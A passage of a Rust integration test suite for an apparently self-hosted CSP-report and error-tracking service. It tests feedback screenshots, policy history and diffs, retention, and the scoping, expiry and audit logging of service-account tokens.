        // Feedback: its own issue, linked to the error, strict privacy, screenshot served as PNG.
        let list = api(
            addr,
            "POST",
            "/api/issues",
            &cookie,
            json!({ "project": project, "report_type": "feedback" }),
        )
        .await
        .json();
        let item = &list["items"][0];
        assert_eq!(list["items"].as_array().unwrap().len(), 1);
        assert_eq!(
            (&item["title"], &item["level"]),
            (&json!("The pay button does nothing."), &json!("info"))
        );
        assert_eq!(item["culprit"], "https://shop.example.com/checkout");
        let id = item["id"].as_i64().unwrap();
        let error_issue: i64 = sqlx::query_scalar(
            "SELECT issue_id FROM events WHERE project_id = $1 AND event_id = '233654131f9c4b04a71da67920d3b2db'")
            .bind(project).fetch_one(&db).await.unwrap();
        let d = api(
            addr,
            "GET",
            &format!("/api/issues/{id}"),
            &cookie,
            Value::Null,
        )
        .await
        .json();
        assert_eq!(d["associated_issue_id"], error_issue);
        let f = &d["latest_event"]["feedback"];
        assert_eq!(f["message"], "The pay button does nothing.\nI tried twice.");
        assert_eq!(f["screenshot"]["content_type"], "image/png");
        let stored: String =
            sqlx::query_scalar("SELECT data::text FROM events WHERE issue_id = $1")
                .bind(id)
                .fetch_one(&db)
                .await
                .unwrap();
        for secret in ["anna@example.com", "Anna", "s3cret"] {
            assert!(!stored.contains(secret), "{secret} in {stored}");
        }

        let raw = |path: String| {
            let cookie = cookie.clone();
            async move {
                let mut s = tokio::net::TcpStream::connect(addr).await.unwrap();
                let req = format!(
                    "GET {path} HTTP/1.1\r\nHost: x\r\nConnection: close\r\nCookie: {cookie}\r\n\r\n"
                );
                s.write_all(req.as_bytes()).await.unwrap();
                let mut buf = vec![];
                s.read_to_end(&mut buf).await.unwrap();
                let at = buf.windows(4).position(|w| w == b"\r\n\r\n").unwrap();
                (
                    String::from_utf8_lossy(&buf[..at]).to_ascii_lowercase(),
                    buf[at + 4..].to_vec(),
                )
            }
        };
        let (head, body) = raw(format!("/api/issues/{id}/screenshot")).await;
        assert!(head.starts_with("http/1.1 200"), "{head}");
        assert!(head.contains("content-type: image/png"), "{head}");
        assert!(head.contains("x-content-type-options: nosniff"), "{head}");
        assert!(head.contains("sandbox"), "{head}");
        let png = sentry::envelope::parse(include_bytes!(
            "../tests/fixtures/sentry-browser-feedback.envelope"
        ))
        .unwrap()
        .items[1]
            .payload
            .to_vec();
        assert_eq!(body, png);
        // The DSN key is public: a resend with the same event_id must not replace the screenshot.
        let original = include_bytes!("../tests/fixtures/sentry-browser-feedback.envelope");
        let at = original
            .windows(png.len())
            .position(|w| w == png.as_slice())
            .unwrap();
        let mut forged = original.to_vec();
        forged[at + png.len() - 1] ^= 0xff;
        post(forged).await;
        assert_eq!(wait_for(&db, errors, project, 3).await, 3);
        let (head, body) = raw(format!("/api/issues/{id}/screenshot")).await;
        assert!(head.starts_with("http/1.1 200"), "{head}");
        assert_eq!(body, png, "the first screenshot stays");
        let (head, _) = raw(format!("/api/issues/{error_issue}/screenshot")).await;
        assert!(head.starts_with("http/1.1 404"), "{head}");
        let key = object_store::path::Path::from(sentry::feedback::screenshot_key(
            project,
            "455d5f9bfee54d09b7530259910c7f5e",
        ));
        assert!(
            object_store::ObjectStoreExt::head(&*blobs, &key)
                .await
                .is_ok()
        );

        // Retention: rollups older than 13 months go, the rest stays.
        sqlx::query("INSERT INTO session_rollup_hour (project_id, bucket, release, environment, status, sessions)
                     VALUES ($1, now() - interval '400 days', 'old', '', 'started', 1)")
            .bind(project).execute(&db).await.unwrap();
        jobs::retention(&db, &blobs).await.unwrap();
        assert_eq!(scalar(&db, started, project).await, 20);
    }

    /// #12: two reports with different policies give two history entries, a diff between them
    /// and report-only coverage per page.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn policy_history_and_diff() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let fixture: Value =
            serde_json::from_slice(include_bytes!("../tests/fixtures/chrome-legacy-host.json"))
                .unwrap();
        let path = format!("/r/{key}");
        for (policy, disposition) in [
            (
                "default-src 'self'; script-src 'self' 'unsafe-inline'",
                "report",
            ),
            (
                "default-src 'self'; script-src 'self' 'nonce-x'; object-src 'none'",
                "enforce",
            ),
        ] {
            let mut body = fixture.clone();
            body["csp-report"]["original-policy"] = json!(policy);
            body["csp-report"]["disposition"] = json!(disposition);
            let ctype = ("Content-Type", "application/csp-report");
            let r = send(addr, "POST", &path, &[ctype], body.to_string().as_bytes()).await;
            assert_eq!(r.status, 204, "{}", r.body);
        }
        let sql = "SELECT count(*) FROM policies WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 2).await, 2);

        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let c = login(addr, &viewer, &pw).await.cookie();
        let list = api(
            addr,
            "GET",
            &format!("/api/projects/{project}/policies"),
            &c,
            Value::Null,
        )
        .await;
        assert_eq!(list.status, 200, "{}", list.body);
        let items = list.json()["items"].as_array().unwrap().clone();
        assert_eq!(items.len(), 2);
        let has = |i: &Value, rule: &str| {
            i["findings"]
                .as_array()
                .unwrap()
                .iter()
                .any(|f| f["rule"] == rule)
        };
        let weak = items
            .iter()
            .find(|i| has(i, "unsafe-inline"))
            .expect("weak policy");
        let strong = items
            .iter()
            .find(|i| !has(i, "unsafe-inline"))
            .expect("strong policy");

        let url = format!(
            "/api/projects/{project}/policies/diff?from={}&to={}",
            weak["id"].as_str().unwrap(),
            strong["id"].as_str().unwrap()
        );
        let d = api(addr, "GET", &url, &c, Value::Null).await;
        assert_eq!(d.status, 200, "{}", d.body);
        assert_eq!(
            d.json()["changes"],
            json!([
                { "directive": "object-src", "status": "added", "added": ["'none'"], "removed": [] },
                { "directive": "script-src", "status": "changed", "added": ["'nonce-…'"], "removed": ["'unsafe-inline'"] },
            ])
        );
        let bad = format!("/api/projects/{project}/policies/diff?from=zz&to=zz");
        assert_eq!(api(addr, "GET", &bad, &c, Value::Null).await.status, 400);

        let now = chrono::Utc::now();
        let url = format!(
            "/api/projects/{project}/policies/coverage?from={}&to={}",
            (now - chrono::TimeDelta::hours(1)).to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
            (now + chrono::TimeDelta::hours(1)).to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
        );
        let cov = api(addr, "GET", &url, &c, Value::Null).await;
        assert_eq!(cov.status, 200, "{}", cov.body);
        assert_eq!(
            cov.json()["items"],
            json!([{ "host": "shop.example.com", "path": "/checkout", "enforce": 1, "report": 1 }])
        );

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// #62: reports that differ only in nonce share one stored policy; retention deletes
    /// policies no report is left for.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn nonce_variants_store_one_policy() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let blobs = st.blobs.clone();
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let mut body: Value =
            serde_json::from_slice(include_bytes!("../tests/fixtures/chrome-legacy-host.json"))
                .unwrap();
        for nonce in ["r4nd0m", "0th3r"] {
            body["csp-report"]["original-policy"] = json!(format!(
                "default-src 'self'; script-src 'nonce-{nonce}' 'strict-dynamic'"
            ));
            let ctype = ("Content-Type", "application/csp-report");
            let r = send(
                addr,
                "POST",
                &format!("/r/{key}"),
                &[ctype],
                body.to_string().as_bytes(),
            )
            .await;
            assert_eq!(r.status, 204, "{}", r.body);
        }
        let sql =
            "SELECT coalesce(sum(report_count), 0)::bigint FROM policies WHERE project_id = $1";
        assert_eq!(wait_for(&db, sql, project, 2).await, 2);
        let rows: Vec<(String, i64)> =
            sqlx::query_as("SELECT policy, report_count FROM policies WHERE project_id = $1")
                .bind(project)
                .fetch_all(&db)
                .await
                .unwrap();
        assert_eq!(
            rows,
            [(
                "default-src 'self'; script-src 'nonce-…' 'strict-dynamic'".to_owned(),
                2
            )]
        );

        // A policy last seen before the raw retention has no reports left: it goes.
        sqlx::query(
            "INSERT INTO policies (project_id, hash, policy, first_seen, last_seen, report_count)
             VALUES ($1, decode('00', 'hex'), 'script-src *', now() - interval '400 days', now() - interval '400 days', 1)",
        )
        .bind(project)
        .execute(&db)
        .await
        .unwrap();
        jobs::retention(&db, &blobs).await.unwrap();
        let count = "SELECT count(*) FROM policies WHERE project_id = $1";
        assert_eq!(wait_for(&db, count, project, 1).await, 1);

        writer.abort();
        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(project)
            .execute(&db)
            .await
            .unwrap();
    }

    /// Same as `api`, with a service account token instead of a session.
    async fn api_token(
        addr: SocketAddr,
        method: &str,
        path: &str,
        token: &str,
        body: Value,
    ) -> Resp {
        let b = if body.is_null() {
            vec![]
        } else {
            body.to_string().into_bytes()
        };
        let bearer = format!("Bearer {token}");
        send(addr, method, path, &[("Authorization", &bearer)], &b).await
    }

    /// Creates a service account; answers its name and id.
    async fn new_account(addr: SocketAddr, admin: &str) -> (String, i64) {
        let name = format!("sa-{}", ingest::random_token(8));
        let r = api(
            addr,
            "POST",
            "/api/service-accounts",
            admin,
            json!({ "name": name, "description": "it" }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        (name, r.json()["id"].as_i64().unwrap())
    }

    /// Creates a token; answers its id and the token.
    async fn new_account_token(
        addr: SocketAddr,
        admin: &str,
        account: i64,
        scopes: &[&str],
    ) -> (i64, String) {
        let path = format!("/api/service-accounts/{account}/tokens");
        let body = json!({ "name": "it", "scopes": scopes });
        let r = api(addr, "POST", &path, admin, body).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let v = r.json();
        let token = v["token"].as_str().unwrap().to_owned();
        assert!(token.starts_with("cspsa_") && token.len() == 70, "{token}");
        (v["id"].as_i64().unwrap(), token)
    }

    /// The whole life of a project with one token and no session (#80, ADR 0030).
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn service_account_configures_a_project() {
        let (db, valkey) = deps().await;
        let addr = spawn(state(db.clone(), valkey).0).await;
        let (admin, pw) = new_user(&db, "admin", false).await;
        let admin_c = login(addr, &admin, &pw).await.cookie();
        let (account_name, account) = new_account(addr, &admin_c).await;
        let scopes = ["projects:create", "config:write"];
        let (token_id, token) = new_account_token(addr, &admin_c, account, &scopes).await;
        let call = |method: &'static str, path: String, body: Value| {
            let token = token.clone();
            async move { api_token(addr, method, &path, &token, body).await }
        };

        // --- project: the answer is the whole project, reading it back gives the same
        let slug = format!("sa-{}", ingest::random_token(8).to_lowercase());
        let new = json!({ "slug": slug, "name": " Shop ", "allowed_hosts": ["Shop.Example"],
                          "sensitive_paths": ["Kasse"], "privacy_level": "identified" });
        let r = call("POST", "/api/projects".into(), new.clone()).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let created = r.json();
        assert_eq!(created["name"], "Shop");
        assert_eq!(created["allowed_hosts"], json!(["shop.example"]));
        assert_eq!(created["sensitive_paths"], json!(["kasse"]));
        assert_eq!(created["privacy_level"], "identified");
        let id = created["id"].as_i64().unwrap();
        let path = format!("/api/projects/{id}");
        let read = call("GET", path.clone(), Value::Null).await.json();
        for field in [
            "id",
            "slug",
            "name",
            "allowed_hosts",
            "sensitive_paths",
            "privacy_level",
            "created_at",
            "archived_at",
        ] {
            assert_eq!(read[field], created[field], "{field}");
        }
        assert_eq!(read["keys"][0]["id"], created["key_id"]);
        assert_eq!(read["keys"][0]["key"], created["key"]);
        let again = call("POST", "/api/projects".into(), new).await;
        assert_eq!(again.status, 409, "the slug is taken");

        // Writing the stored values again changes nothing.
        let same = json!({ "name": read["name"], "allowed_hosts": read["allowed_hosts"],
                           "sensitive_paths": read["sensitive_paths"], "privacy_level": read["privacy_level"] });
        assert_eq!(call("PATCH", path.clone(), same).await.status, 204);
        assert_eq!(
            call("GET", path.clone(), Value::Null).await.json(),
            read,
            "unchanged"
        );
        for name in ["", "  ", &"x".repeat(121)] {
            let r = call("PATCH", path.clone(), json!({ "name": name })).await;
            assert_eq!(r.status, 400, "{name:?}");
        }
        let r = call("PATCH", path.clone(), json!({ "name": "Shop 2" })).await;
        assert_eq!(r.status, 204);

        // --- ingest key: created with its id, so it can be revoked
        let keys = format!("{path}/keys");
        let key = call("POST", keys.clone(), json!({ "label": "web" })).await;
        assert_eq!(key.status, 200, "{}", key.body);
        let key = key.json();
        assert_eq!(key["label"], "web");
        let r = call("DELETE", format!("{keys}/{}", key["id"]), Value::Null).await;
        assert_eq!(r.status, 204);
        let read = call("GET", path.clone(), Value::Null).await.json();
        let stored = read["keys"].as_array().unwrap();
        let stored = stored.iter().find(|k| k["id"] == key["id"]).unwrap();
        assert_eq!(stored["key"], key["key"]);
        assert!(stored["revoked_at"].is_string());

        // --- integration and alert rule
        let hook = json!({ "name": format!("hook-{slug}"), "kind": "webhook",
                           "config": { "url": "https://hook.example/x" }, "project_ids": [id] });
        let r = call("POST", "/api/integrations".into(), hook.clone()).await;
        assert_eq!(r.status, 200, "{}", r.body);
        assert!(r.json()["signing_secret"].is_string());
        let integration = r.json()["id"].as_i64().unwrap();
        let ipath = format!("/api/integrations/{integration}");
        let read = call("GET", ipath.clone(), Value::Null).await.json();
        for field in ["name", "kind", "config", "project_ids"] {
            assert_eq!(read[field], hook[field], "{field}");
        }
        assert_eq!(read["has_secret"], true);
        // The answer of a target is for admins only: it could come from an internal service.
        sqlx::query("UPDATE integrations SET last_error = 'internal answer', last_error_at = now() WHERE id = $1")
            .bind(integration)
            .execute(&db)
            .await
            .unwrap();
        let read = call("GET", ipath.clone(), Value::Null).await.json();
        assert!(read["last_error"].is_null() && read["last_error_at"].is_string());
        let list = call("GET", "/api/integrations".into(), Value::Null).await;
        assert!(!list.body.contains("internal answer"));
        let read = api(addr, "GET", &ipath, &admin_c, Value::Null).await.json();
        assert_eq!(read["last_error"], "internal answer");
        let r = call("PATCH", ipath.clone(), json!({ "enabled": false })).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let rule = json!({ "project_id": id, "name": "New", "trigger": "issue.new", "targets": [integration] });
        let r = call("POST", "/api/alerts".into(), rule.clone()).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let rpath = format!("/api/alerts/{}", r.json()["id"]);
        let read = call("GET", rpath.clone(), Value::Null).await.json();
        for field in ["project_id", "name", "trigger", "targets"] {
            assert_eq!(read[field], rule[field], "{field}");
        }
        assert_eq!(read["created_by"], account_name.as_str());
        let r = call("PATCH", rpath.clone(), json!({ "severity": "critical" })).await;
        assert_eq!(r.status, 204);
        let list = call("GET", format!("/api/alerts?project={id}"), Value::Null).await;
        assert_eq!(list.json()[0]["severity"], "critical");

        // --- settings: written as read
        let settings = call("GET", "/api/settings".into(), Value::Null)
            .await
            .json();
        let put = call("PUT", "/api/settings".into(), settings["settings"].clone()).await;
        assert_eq!(put.status, 200, "{}", put.body);
        assert_eq!(put.json(), settings["settings"]);

        // --- clean up: destroying a project archives it, it stays readable
        assert_eq!(call("DELETE", rpath.clone(), Value::Null).await.status, 204);
        assert_eq!(call("DELETE", ipath.clone(), Value::Null).await.status, 204);
        assert_eq!(call("GET", rpath, Value::Null).await.status, 404);
        assert_eq!(call("GET", ipath, Value::Null).await.status, 404);
        let r = call("PATCH", path.clone(), json!({ "archived": true })).await;
        assert_eq!(r.status, 204);
        let read = call("GET", path, Value::Null).await.json();
        assert!(read["archived_at"].is_string());
        let missing = call("GET", "/api/projects/0".into(), Value::Null).await;
        assert_eq!(missing.status, 404);

        // --- the audit log names account and token for every change
        let audit = api(addr, "GET", "/api/audit?limit=500", &admin_c, Value::Null)
            .await
            .json();
        let mut actions: Vec<&str> = audit
            .as_array()
            .unwrap()
            .iter()
            .filter(|a| a["service_account_id"] == account)
            .map(|a| {
                assert_eq!(a["actor"], account_name.as_str());
                assert_eq!(a["token_id"], token_id);
                assert_eq!(a["token"], "it");
                a["action"].as_str().unwrap()
            })
            .collect();
        actions.reverse();
        assert_eq!(
            actions,
            [
                "project.create",
                "project.update",
                "project.update",
                "key.create",
                "key.revoke",
                "integration.create",
                "integration.update",
                "alert.create",
                "alert.update",
                "settings.update",
                "alert.delete",
                "integration.delete",
                "project.update",
            ]
        );
        assert!(!audit.to_string().contains(&token), "never the token");

        sqlx::query("DELETE FROM projects WHERE id = $1")
            .bind(id)
            .execute(&db)
            .await
            .unwrap();
    }

    /// What a service account token must not do, and when it stops working (#80, ADR 0030).
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn service_account_tokens_are_limited() {
        let (db, valkey) = deps().await;
        let (project, _) = new_project(&db).await;
        let addr = spawn(state(db.clone(), valkey).0).await;
        let (admin, pw) = new_user(&db, "admin", false).await;
        let admin_c = login(addr, &admin, &pw).await.cookie();
        let (analyst, apw) = new_user(&db, "analyst", false).await;
        let analyst_c = login(addr, &analyst, &apw).await.cookie();

        // --- management: admins with a session only, input is checked
        let accounts = "/api/service-accounts";
        for (method, body) in [("GET", Value::Null), ("POST", json!({ "name": "x" }))] {
            let r = api(addr, method, accounts, &analyst_c, body).await;
            assert_eq!(r.status, 403, "{method}");
        }
        let (name, account) = new_account(addr, &admin_c).await;
        let apath = format!("{accounts}/{account}");
        let tokens = format!("{apath}/tokens");
        let r = api(addr, "POST", accounts, &admin_c, json!({ "name": name })).await;
        assert_eq!(r.status, 409);
        let r = api(addr, "POST", accounts, &admin_c, json!({ "name": " " })).await;
        assert_eq!(r.status, 400);
        let long = json!({ "description": "x".repeat(501) });
        let r = api(addr, "PATCH", &apath, &admin_c, long).await;
        assert_eq!(r.status, 400);
        let nobody = format!("{accounts}/0");
        let r = api(addr, "PATCH", &nobody, &admin_c, json!({})).await;
        assert_eq!(r.status, 404);
        for bad in [
            json!({ "name": "t", "scopes": [] }),
            json!({ "name": "t", "scopes": ["users:write"] }),
            json!({ "name": "", "scopes": ["config:write"] }),
            json!({ "name": "t", "scopes": ["config:write"], "expires_at": "2020-01-01T00:00:00Z" }),
        ] {
            let r = api(addr, "POST", &tokens, &admin_c, bad.clone()).await;
            assert_eq!(r.status, 400, "{bad}");
        }

        // --- each scope alone allows only its part
        let (_, create) = new_account_token(addr, &admin_c, account, &["projects:create"]).await;
        let (config_id, config) =
            new_account_token(addr, &admin_c, account, &["config:write"]).await;
        let ppath = format!("/api/projects/{project}");
        let config_calls = [
            ("GET", "/api/projects".to_owned(), Value::Null),
            ("GET", ppath.clone(), Value::Null),
            ("PATCH", ppath.clone(), json!({ "name": "IT" })),
            ("POST", format!("{ppath}/keys"), json!({})),
            ("DELETE", format!("{ppath}/keys/0"), Value::Null),
            ("GET", "/api/settings".to_owned(), Value::Null),
            ("GET", "/api/integrations".to_owned(), Value::Null),
            ("GET", "/api/integrations/0".to_owned(), Value::Null),
            ("POST", "/api/integrations".to_owned(), json!({})),
            ("PATCH", "/api/integrations/0".to_owned(), json!({})),
            ("DELETE", "/api/integrations/0".to_owned(), Value::Null),
            ("GET", format!("/api/alerts?project={project}"), Value::Null),
            ("GET", "/api/alerts/0".to_owned(), Value::Null),
            ("POST", "/api/alerts".to_owned(), json!({})),
            ("PATCH", "/api/alerts/0".to_owned(), json!({})),
            ("DELETE", "/api/alerts/0".to_owned(), Value::Null),
        ];
        for (method, path, body) in &config_calls {
            let r = api_token(addr, method, path, &create, body.clone()).await;
            assert_eq!(r.status, 403, "projects:create {method} {path}");
            assert_eq!(r.json()["error"], "insufficient_scope");
            let r = api_token(addr, method, path, &config, body.clone()).await;
            assert!(
                matches!(r.status, 200 | 204 | 400 | 404),
                "config:write {method} {path}: {}",
                r.status
            );
        }
        let put = json!({ "retention_raw_days": 0, "retention_hourly_days": 0, "noise_hosts": [] });
        let r = api_token(addr, "PUT", "/api/settings", &create, put.clone()).await;
        assert_eq!(r.status, 403);
        let r = api_token(addr, "PUT", "/api/settings", &config, put).await;
        assert_eq!(r.status, 400);
        let slug = format!("sa-{}", ingest::random_token(8).to_lowercase());
        let new = json!({ "slug": slug, "name": "SA" });
        let r = api_token(addr, "POST", "/api/projects", &config, new.clone()).await;
        assert_eq!(r.status, 403);
        let r = api_token(addr, "POST", "/api/projects", &create, new).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let created = r.json()["id"].as_i64().unwrap();
        assert!(
            !r.json()["sensitive_paths"].as_array().unwrap().is_empty(),
            "defaults apply when nothing is sent"
        );

        // --- everything else stays closed to tokens
        let own = format!("{tokens}/{config_id}");
        for (method, path) in [
            ("GET", "/api/auth/me"),
            ("GET", "/api/users"),
            ("POST", "/api/users"),
            ("GET", "/api/tokens"),
            ("POST", "/api/tokens"),
            ("GET", accounts),
            ("POST", accounts),
            ("PATCH", apath.as_str()),
            ("POST", tokens.as_str()),
            ("DELETE", own.as_str()),
            ("GET", "/api/audit"),
            ("POST", "/api/reports"),
            ("POST", "/api/reports/export"),
            ("POST", "/api/issues"),
            ("GET", "/api/events/1"),
            ("POST", "/api/logs"),
            ("GET", "/api/traces/1"),
            ("POST", "/api/query/kpis"),
            ("GET", "/api/views"),
            ("GET", "/api/stream"),
            ("POST", "/api/integrations/0/test"),
            ("GET", "/api/integrations/0/deliveries"),
            ("GET", "/api/alerts/0/deliveries"),
            ("GET", "/api/0/organizations/default/chunk-upload/"),
        ] {
            let r = api_token(addr, method, path, &config, Value::Null).await;
            assert_eq!(r.status, 401, "{method} {path}");
        }
        let upload = json!({ "name": "ci", "projects": [project] });
        let upload = api(addr, "POST", "/api/tokens", &admin_c, upload).await;
        let upload = upload.json()["token"].as_str().unwrap().to_owned();
        // No body: the server answers before reading one and may reset the connection.
        for (method, path, _) in &config_calls {
            let r = api_token(addr, method, path, &upload, Value::Null).await;
            assert_eq!(r.status, 401, "upload token {method} {path}");
        }

        // --- a Bearer header decides alone; other schemes leave the session in charge
        for (authorization, status) in [
            ("Bearer cspsa_0000", 401),
            ("Bearer", 401),
            ("Basic dXNlcjpwdw==", 200),
        ] {
            let headers = [
                ("Cookie", admin_c.as_str()),
                ("Authorization", authorization),
            ];
            let r = send(addr, "GET", &ppath, &headers, b"").await;
            assert_eq!(r.status, status, "{authorization}");
        }
        let r = send(addr, "GET", &ppath, &[], b"").await;
        assert_eq!(r.status, 401);

        // --- roles still hold for sessions: only admins see keys and configs
        let r = api(addr, "GET", &ppath, &analyst_c, Value::Null).await;
        assert_eq!((r.status, &r.json()["keys"]), (200, &json!([])));

        // --- disabled account, expired token, revoked token: 401 on the next request
        let get = |token: String| {
            let path = ppath.clone();
            async move {
                let r = api_token(addr, "GET", &path, &token, Value::Null).await;
                r.status
            }
        };
        let list = api(addr, "GET", accounts, &admin_c, Value::Null).await;
        assert!(!list.body.contains(&config), "the list never shows a token");
        let list = list.json();
        let listed = list.as_array().unwrap();
        let listed = listed.iter().find(|a| a["id"] == account).unwrap();
        let listed = listed["tokens"].as_array().unwrap();
        let row = listed.iter().find(|t| t["id"] == config_id).unwrap();
        assert_eq!(row["scopes"], json!(["config:write"]));
        assert!(row["last_used_at"].is_string());

        assert_eq!(get(config.clone()).await, 200);
        let r = api(addr, "PATCH", &apath, &admin_c, json!({ "disabled": true })).await;
        assert_eq!(r.status, 204);
        assert_eq!(get(config.clone()).await, 401);
        let body = json!({ "name": "t", "scopes": ["config:write"] });
        let r = api(addr, "POST", &tokens, &admin_c, body).await;
        assert_eq!(r.status, 400, "no tokens for a disabled account");
        let r = api(
            addr,
            "PATCH",
            &apath,
            &admin_c,
            json!({ "disabled": false }),
        )
        .await;
        assert_eq!(r.status, 204);
        assert_eq!(get(config.clone()).await, 200);

        let expires = |interval: &'static str| {
            sqlx::query("UPDATE service_account_tokens SET expires_at = now() + $2::text::interval WHERE id = $1")
                .bind(config_id)
                .bind(interval)
                .execute(&db)
        };
        expires("1 hour").await.unwrap();
        assert_eq!(get(config.clone()).await, 200);
        expires("-1 second").await.unwrap();
        assert_eq!(get(config.clone()).await, 401);
        expires("1 hour").await.unwrap();

        let r = api(addr, "DELETE", &own, &admin_c, Value::Null).await;
        assert_eq!(r.status, 204);
        assert_eq!(get(config).await, 401);

        for id in [project, created] {
            sqlx::query("DELETE FROM projects WHERE id = $1")
                .bind(id)
                .execute(&db)
                .await
                .unwrap();
        }
    }
}
